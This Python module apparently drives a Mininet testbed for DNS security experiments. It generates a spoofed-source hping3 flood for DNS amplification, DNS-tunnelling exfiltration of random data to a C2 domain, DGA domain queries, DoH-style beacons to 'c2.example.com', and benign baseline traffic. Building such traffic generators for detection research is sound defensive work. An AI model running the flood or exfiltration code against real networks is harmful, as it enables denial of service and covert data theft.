#!/usr/bin/env python3
"""
Attack scenario generators for DNS security testing
"""

import time
import random
import string
import base64
from typing import List
from mininet.node import Host


class AttackScenario:
    """Base class for attack scenarios"""
    
    def __init__(self, attacker: Host, target: Host = None):
        self.attacker = attacker
        self.target = target
    
    def run(self, duration: int):
        """Run attack scenario"""
        raise NotImplementedError


class DNSAmplificationAttack(AttackScenario):
    """
    DNS Amplification Attack
    Sends spoofed DNS queries to amplify traffic to victim
    """
    
    def __init__(self, attacker: Host, dns_server: Host, victim_ip: str):
        super().__init__(attacker)
        self.dns_server = dns_server
        self.victim_ip = victim_ip
    
    def run(self, duration: int = 60, rate: int = 100):
        """
        Run DNS amplification attack
        
        Args:
            duration: Attack duration in seconds
            rate: Queries per second
        """
        print(f"[*] Starting DNS Amplification Attack")
        print(f"    Attacker: {self.attacker.name}")
        print(f"    DNS Server: {self.dns_server.IP()}")
        print(f"    Victim: {self.victim_ip}")
        print(f"    Duration: {duration}s, Rate: {rate} qps")
        
        # Use hping3 or scapy for spoofed queries
        cmd = (
            f"timeout {duration}s "
            f"hping3 -2 -p 53 --flood "
            f"-a {self.victim_ip} "  # Spoof source IP
            f"-d 512 "  # Large query
            f"{self.dns_server.IP()} &"
        )
        
        self.attacker.cmd(cmd)
        print(f"[+] DNS Amplification attack started")


class DNSExfiltrationAttack(AttackScenario):
    """
    DNS Exfiltration Attack
    Exfiltrates data through DNS queries
    """
    
    def __init__(self, attacker: Host, dns_server: str, domain: str):
        super().__init__(attacker)
        self.dns_server = dns_server
        self.domain = domain
    
    def run(self, duration: int = 60, rate: int = 10):
        """
        Run DNS exfiltration attack
        
        Args:
            duration: Attack duration in seconds
            rate: Queries per second
        """
        print(f"[*] Starting DNS Exfiltration Attack")
        print(f"    Attacker: {self.attacker.name}")
        print(f"    C2 Domain: {self.domain}")
        print(f"    Duration: {duration}s, Rate: {rate} qps")
        
        # Generate exfiltration script
        script = f"""
import time
import random
import string
import subprocess

duration = {duration}
rate = {rate}
domain = "{self.domain}"
dns_server = "{self.dns_server}"

end_time = time.time() + duration
while time.time() < end_time:
    # Generate random data to exfiltrate
    data = ''.join(random.choices(string.hexdigits.lower(), k=32))
    query = f"{{data}}.data.{{domain}}"
    
    # Send DNS query
    subprocess.run(['dig', f'@{{dns_server}}', query, '+short'], 
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    time.sleep(1.0 / rate)
"""
        
        # Write and execute script
        script_path = f"/tmp/exfil_{self.attacker.name}.py"
        self.attacker.cmd(f"cat > {script_path} << 'EOF'\n{script}\nEOF")
        self.attacker.cmd(f"python3 {script_path} &")
        
        print(f"[+] DNS Exfiltration attack started")


class DGAAttack(AttackScenario):
    """
    DGA (Domain Generation Algorithm) Attack
    Simulates botnet C2 communication using DGA domains
    """
    
    def __init__(self, attacker: Host, dns_server: str):
        super().__init__(attacker)
        self.dns_server = dns_server
    
    def generate_dga_domain(self, seed: int) -> str:
        """Generate DGA domain"""
        random.seed(seed)
        length = random.randint(8, 16)
        domain = ''.join(random.choices(string.ascii_lowercase, k=length))
        tld = random.choice(['com', 'net', 'org'])
        return f"{domain}.{tld}"
    
    def run(self, duration: int = 60, rate: int = 50):
        """
        Run DGA attack
        
        Args:
            duration: Attack duration in seconds
            rate: Queries per second
        """
        print(f"[*] Starting DGA Attack")
        print(f"    Attacker: {self.attacker.name}")
        print(f"    Duration: {duration}s, Rate: {rate} qps")
        
        script = f"""
import time
import random
import string
import subprocess

duration = {duration}
rate = {rate}
dns_server = "{self.dns_server}"

end_time = time.time() + duration
counter = 0
while time.time() < end_time:
    # Generate DGA domain
    random.seed(counter)
    length = random.randint(8, 16)
    domain = ''.join(random.choices(string.ascii_lowercase, k=length))
    tld = random.choice(['com', 'net', 'org'])
    query = f"{{domain}}.{{tld}}"
    
    # Send DNS query
    subprocess.run(['dig', f'@{{dns_server}}', query, '+short'], 
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    counter += 1
    time.sleep(1.0 / rate)
"""
        
        script_path = f"/tmp/dga_{self.attacker.name}.py"
        self.attacker.cmd(f"cat > {script_path} << 'EOF'\n{script}\nEOF")
        self.attacker.cmd(f"python3 {script_path} &")
        
        print(f"[+] DGA attack started")


class EncryptedMaliciousTraffic(AttackScenario):
    """
    Malicious Encrypted DNS Traffic (DoH C2)
    Simulates malicious DoH traffic for C2 communication
    
    NOTE: Generates synthetic HTTPS traffic to port 443 to simulate DoH
    without requiring external internet or a real DoH server
    """
    
    def __init__(self, attacker: Host, doh_server: str):
        super().__init__(attacker)
        self.doh_server = doh_server
    
    def run(self, duration: int = 60, rate: int = 30):
        """
        Run encrypted malicious traffic
        
        Args:
            duration: Attack duration in seconds
            rate: Requests per second
        """
        print(f"[*] Starting Encrypted Malicious Traffic (DoH C2)")
        print(f"    Attacker: {self.attacker.name}")
        print(f"    DoH Server: {self.doh_server}:443")
        print(f"    Duration: {duration}s, Rate: {rate} rps")
        
        # Generate synthetic HTTPS-like traffic using Python sockets
        # This creates actual TCP connections to port 443 that the controller can see
        script = f"""
import time
import random
import string
import socket
import ssl

duration = {duration}
rate = {rate}
server_ip = "{self.doh_server}"

end_time = time.time() + duration
request_count = 0

while time.time() < end_time:
    try:
        # Create TCP socket to port 443
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(2)
        
        # Connect to port 443 (DoH port)
        sock.connect((server_ip, 443))
        
        # Send some data to simulate HTTPS/DoH request
        # This generates real TCP traffic that the controller can analyze
        data = ''.join(random.choices(string.hexdigits.lower(), k=16))
        domain = f"{{data}}.c2.example.com"
        
        # Simulate TLS ClientHello + DoH query (random bytes)
        # This creates packet patterns similar to real encrypted DNS
        request = b'GET /dns-query?name=' + domain.encode() + b' HTTP/1.1\\r\\n'
        request += b'Host: ' + server_ip.encode() + b'\\r\\n'
        request += b'Accept: application/dns-json\\r\\n'
        request += b'\\r\\n'
        
        sock.send(request)
        
        # Try to receive (will likely fail, but generates bidirectional traffic)
        try:
            sock.recv(1024)
        except:
            pass
        
        sock.close()
        request_count += 1
        
    except Exception as e:
        # Connection will likely fail, but we generated the TCP traffic
        pass
    
    # Random burst pattern (malicious characteristic)
    if random.random() < 0.3:
        time.sleep(0.01)  # Burst
    else:
        time.sleep(1.0 / rate)

print(f"Generated {{request_count}} encrypted DNS connections")
"""
        
        script_path = f"/tmp/doh_malicious_{self.attacker.name}.py"
        self.attacker.cmd(f"cat > {script_path} << 'EOF'\n{script}\nEOF")
        self.attacker.cmd(f"python3 {script_path} &")
        
        print(f"[+] Encrypted malicious traffic started (TCP port 443)")


class BenignTraffic:
    """
    Generate benign DNS traffic
    """
    
    def __init__(self, host: Host, dns_server: str, domains_file: str = None):
        self.host = host
        self.dns_server = dns_server
        self.domains_file = domains_file
    
    def run(self, duration: int = 300, rate: int = 5):
        """
        Generate benign DNS traffic
        
        Args:
            duration: Duration in seconds
            rate: Queries per second
        """
        print(f"[*] Starting Benign Traffic")
        print(f"    Host: {self.host.name}")
        print(f"    Duration: {duration}s, Rate: {rate} qps")
        
        # List of popular domains
        domains = [
            'google.com', 'facebook.com', 'youtube.com', 'amazon.com',
            'wikipedia.org', 'twitter.com', 'instagram.com', 'linkedin.com',
            'reddit.com', 'netflix.com', 'github.com', 'stackoverflow.com'
        ]
        
        script = f"""
import time
import random
import subprocess

duration = {duration}
rate = {rate}
dns_server = "{self.dns_server}"
domains = {domains}

end_time = time.time() + duration
while time.time() < end_time:
    domain = random.choice(domains)
    
    # Send DNS query
    subprocess.run(['dig', f'@{{dns_server}}', domain, '+short'], 
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    time.sleep(1.0 / rate)
"""
        
        script_path = f"/tmp/benign_{self.host.name}.py"
        self.host.cmd(f"cat > {script_path} << 'EOF'\n{script}\nEOF")
        self.host.cmd(f"python3 {script_path} &")
        
        print(f"[+] Benign traffic started")


def stop_all_traffic(hosts: List[Host]):
    """Stop all traffic generators"""
    print("[*] Stopping all traffic generators...")
    for host in hosts:
        host.cmd('killall python3 2>/dev/null')
        host.cmd('killall hping3 2>/dev/null')
        host.cmd('killall dig 2>/dev/null')
        host.cmd('killall curl 2>/dev/null')
    print("[+] All traffic stopped")

